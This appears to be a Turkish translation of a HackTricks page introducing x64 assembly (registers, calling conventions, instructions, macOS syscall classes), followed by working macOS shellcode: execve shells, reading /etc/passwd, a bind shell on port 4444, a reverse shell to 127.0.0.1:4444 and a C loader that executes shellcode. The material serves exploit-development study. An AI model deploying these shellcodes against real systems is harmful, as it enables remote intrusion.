# <span class="translation-source-anchor" id="introduction-to-x64"></span>x64'e Giriş

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**x64'e Giriş**

x64, x86-64 veya AMD64 olarak da bilinir ve x86 komut kümesi mimarisinin 64 bitlik uzantısıdır. Masaüstü ve sunucu bilgisayarlarında yaygın olarak kullanılmaya devam eder ve Intel tabanlı Mac'lerde kullanılan mimaridir; Apple çipli Mac'lerde ise arm64 kullanılır. Intel'in mimari kılavuzlarında, aşağıda özetlenen yazmaçlar, komut kümesi ve çalışma modları tanımlanır. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**Yazmaçlar**

x64, x86 mimarisini genişleterek **genel amaçlı 16 yazmaç** sunar; bunlar `rax`, `rbx`, `rcx`, `rdx` olarak adlandırılır, `rbp`, `rsp`, `rsi`, `rdi`, `r8` ile `r15` arası. Bunların her biri **64 bitlik** (8 bayt) bir değer saklayabilir. Bu yazmaçların ayrıca uyumluluk ve belirli görevler için 32 bitlik, 16 bitlik ve 8 bitlik alt yazmaçları vardır.

1. **`rax`** - Geleneksel olarak işlevlerin **dönüş değerleri** için kullanılır.
2. **`rbx`** - Bellek işlemlerinde genellikle **taban yazmacı** olarak kullanılır.
3. **`rcx`** - Genellikle **döngü sayaçları** için kullanılır.
4. **`rdx`** - Genişletilmiş aritmetik işlemleri de dahil olmak üzere çeşitli amaçlarla kullanılır.
5. **`rbp`** - Yığın çerçevesinin **taban işaretçisi** .
6. **`rsp`** - Yığının en üstünü izleyen **yığın işaretçisi**.
7. **`rsi`** ve **`rdi`** - Dize/bellek işlemlerinde **kaynak** ve **hedef** dizinleri için kullanılır.
8. **`r8`** ile **`r15`** arası - x64'te sunulan ek genel amaçlı yazmaçlar.

### <span class="translation-source-anchor" id="calling-convention"></span>**Çağrı Kuralı**

x64 çağrı kuralı işletim sistemine göre değişir. Örneğin:

- **Windows**: İlk **dört parametre** **`rcx`**, **`rdx`**, **`r8`** ve **`r9`** yazmaçlarında iletilir. Sonraki parametreler yığına itilir. Dönüş değeri **`rax`** yazmacında bulunur.
- **System V (UNIX benzeri sistemlerde yaygın olarak kullanılır)**: İlk **altı tamsayı veya işaretçi parametresi** **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`** yazmaçlarında iletilir, ve **`r9`** yazmacında. Dönüş değeri de **`rax`** yazmacındadır.

İşlevin altıdan fazla girdisi varsa **geri kalanlar yığında iletilir**. Yığın işaretçisi olan **RSP**, **16 bayt hizalı** olmalıdır; başka bir deyişle, herhangi bir çağrı yapılmadan önce gösterdiği adres 16'ya bölünebilmelidir. Bu, normalde bir işlev çağrısı yapmadan önce kabuk kodumuzdaki RSP'nin düzgün hizalandığından emin olmamız gerektiği anlamına gelir. Ancak uygulamada, bu gereklilik karşılanmasa bile sistem çağrıları çoğu zaman çalışır.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Swift'te Çağrı Kuralı

Swift'in **burada** bulunabilecek kendine ait bir [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)çağrı kuralı vardır.

### <span class="translation-source-anchor" id="common-instructions"></span>**Yaygın Komutlar**

x64 komutları, önceki x86 komutlarıyla uyumluluğu korurken yeni komutlar da sunan zengin bir kümeye sahiptir.

- **`mov`**: Bir değeri bir **yazmaçtan** veya **bellek konumundan** diğerine **taşır** .
  - Örnek: `mov rax, rbx` — Değeri `rbx`'ten `rax`'e taşır.
- **`push`** ve **`pop`**: Değerleri **yığına** iter veya yığından alır.
  - Örnek: `push rax` — `rax`'teki değeri yığına iter.
  - Örnek: `pop rax` — Yığının en üstündeki değeri alıp `rax`'e koyar.
- **`add`** ve **`sub`**: **Toplama** ve **çıkarma** işlemleri.
  - Örnek: `add rax, rcx` — `rax` ve `rcx`'teki değerleri toplar ve sonucu `rax`'te saklar.
- **`mul`** ve **`div`**: **Çarpma** ve **bölme** işlemleri. Not: Bu komutların işlenen kullanımıyla ilgili belirli davranışları vardır.
- **`call`** ve **`ret`**: **İşlevleri çağırmak** ve **işlevlerden dönmek** için kullanılır.
- **`int`**: Yazılımsal bir **kesmeyi** tetiklemek için kullanılır. Örneğin, 32 bit x86 Linux'ta sistem çağrıları için `int 0x80` kullanılırdı.
- **`cmp`**: İki değeri **karşılaştırır** ve sonuca göre CPU'nun bayraklarını ayarlar.
  - Örnek: `cmp rax, rdx` — `rax` ile `rdx`'i karşılaştırır.
- **`je`, `jne`, `jl`, `jge`, ...**: Önceki bir `cmp` veya testin sonucuna göre denetim akışını değiştiren **koşullu dallanma** komutlarıdır.
  - Örnek: `cmp rax, rdx` komutunun ardından `je label` — `rax`, `rdx`'e eşitse `label`'a dallanır.
- **`syscall`**: Bazı x64 sistemlerde (modern Unix gibi) **sistem çağrıları** için kullanılır.
- **`sysenter`**: Bazı platformlarda kullanılan, optimize edilmiş bir **sistem çağrısı** komutudur.

### <span class="translation-source-anchor" id="function-prologue"></span>**Fonksiyon Ön Bölümü**

1. **Eski temel işaretçiyi yığına it**: `push rbp` (çağıranın temel işaretçisini kaydeder)
2. **Geçerli yığın işaretçisini temel işaretçiye taşı**: `mov rbp, rsp` (geçerli işlev için yeni temel işaretçiyi ayarlar)
3. **Yerel değişkenler için yığında alan ayır**: `sub rsp, <size>` (`<size>` gereken bayt sayısıdır)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Fonksiyon Son Bölümü**

1. **Geçerli temel işaretçiyi yığın işaretçisine taşı**: `mov rsp, rbp` (yerel değişkenlerin alanını serbest bırakır)
2. **Eski temel işaretçiyi yığından çıkar**: `pop rbp` (çağıranın temel işaretçisini geri yükler)
3. **Geri dön**: `ret` (denetimi çağırana geri verir)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>sistem çağrıları

Farklı sistem çağrısı sınıfları vardır; bunları [**burada bulabilirsiniz**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**:**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Ardından, her sistem çağrısının numarasını [**bu URL'de bulabilirsiniz**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**:**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Dolayısıyla, **Unix/BSD sınıfındaki** `open` sistem çağrısını (**5**) kullanmak için şunu eklemeniz gerekir: `0x2000000`

Böylece open çağrısını yapmak için kullanılacak sistem çağrısı numarası `0x2000005` olur.

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode’lar

Derlemek için:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Baytları çıkarmak için:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>Shellcode’u test etmek için C kodu</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Kabuk

Aşağıdaki minimal örnekler, macOS x86-64 sistem çağrısı kuralını kullanarak `execve`'yi çağırır:

İlgili ARM64 uygulaması ve özgün kabuk kodu kaynağı için [ARM64 temel assembly sayfasına](arm64-basic-assembly.md#shell) bakın.

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>cat ile oku

Amaç `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)` komutunu çalıştırmaktır; dolayısıyla ikinci bağımsız değişken (x1), parametrelerden oluşan bir dizidir (bellekte bunlar adreslerden oluşan bir yığın demektir).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Komutu sh ile çağır

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Bağlanan kabuk

[https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) üzerinden **4444 numaralı bağlantı noktasında**<sup>[[2]](#references)</sup> bağlanan kabuk

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Ters kabuk

[https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html) üzerinden ters kabuk. **127.0.0.1:4444**<sup>[[3]](#references)</sup> adresine ters kabuk

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Intel - Intel 64 ve IA-32 Mimarileri Yazılım Geliştirici Kılavuzları](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - macOS TCP 4444 Bağlama Kabuğu (Null-Free) Kabuk Kodu](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - macOS 127.0.0.1:4444 Ters Kabuk Kabuğu Kodu](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
